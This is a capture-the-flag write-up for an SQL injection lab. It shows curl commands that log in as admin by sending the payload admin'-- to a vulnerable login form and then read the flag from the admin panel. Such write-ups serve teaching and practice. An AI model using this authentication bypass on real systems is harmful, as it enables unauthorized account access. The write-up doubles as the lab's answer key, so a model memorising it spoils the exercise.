# Writeup: Hacker's Haven: SQL Injection

## Attack vector

`POST /login` concatenates `username` and `password` into the SQL query. Any row returned logs
the user in as that row's username; the admin panel (`/admin`) shows the flag to the `admin` user.

## Tools

- `curl` (or a browser)

## Steps

### 1. Bypass the login as admin

```bash
curl -s -i -c jar.txt -d "username=admin'--&password=x" http://TARGET/login
# HTTP/1.0 302 Found
# Location: /admin
# Set-Cookie: session=...
```

`admin'--` closes the string and comments out the password check, so the query returns the admin row.

### 2. Open the admin panel with that session

```bash
curl -s -b jar.txt http://TARGET/admin
# <h1>Admin panel</h1><p>Forum secret: CTF{...}</p>
```

## Flag

Generated for each lab instance: `CTF{SQL_injection_is_so_ez_<16 hex chars>}`.
